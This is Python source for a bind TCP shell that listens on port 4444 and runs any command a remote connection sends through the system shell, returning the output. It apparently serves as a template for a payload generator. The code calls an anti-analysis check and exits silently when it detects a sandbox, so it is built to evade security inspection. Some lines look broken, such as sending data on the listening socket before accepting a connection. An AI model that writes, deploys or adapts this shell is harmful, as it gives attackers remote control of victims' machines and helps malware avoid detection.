import socket
import subprocess
import os
import sys
from modules.anti_analysis import is_analysis_environment

def bind_tcp_shell(port):
    if is_analysis_environment():
        # If analysis environment detected, exit silently or perform decoy actions
        sys.exit(0)

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("0.0.0.0", port))
        s.listen(1)
        s.sendall(b"[*] Listening for incoming connections...\n")
        conn, addr = s.accept()
        conn.sendall(b"[*] Connection Established from " + str(addr).encode() + b"!\n")

        while True:
            command = conn.recv(1024).decode().strip()
            if command.lower() == 'exit':
                break

            if command.lower() == 'cd':
                conn.sendall(b"Please specify a directory to change to.\n")
                continue
            
            if command.lower().startswith('cd '):
                try:
                    os.chdir(command[3:].strip())
                    conn.sendall(b"Changed directory to " + os.getcwd().encode() + b"\n")
                except FileNotFoundError:
                    conn.sendall(b"Directory not found.\n")
                except Exception as e:
                    conn.sendall(str(e).encode() + b"\n")
                continue

            try:
                proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                stdout_value = proc.stdout.read() + proc.stderr.read()
                conn.sendall(stdout_value + b"\n")
            except Exception as e:
                conn.sendall(str(e).encode() + b"\n")
    except Exception as e:
        pass
    finally:
        conn.close()
        s.close()

if __name__ == "__main__":
    # This will be replaced by the tool with actual Port
    LPORT = 4444
    bind_tcp_shell(LPORT)
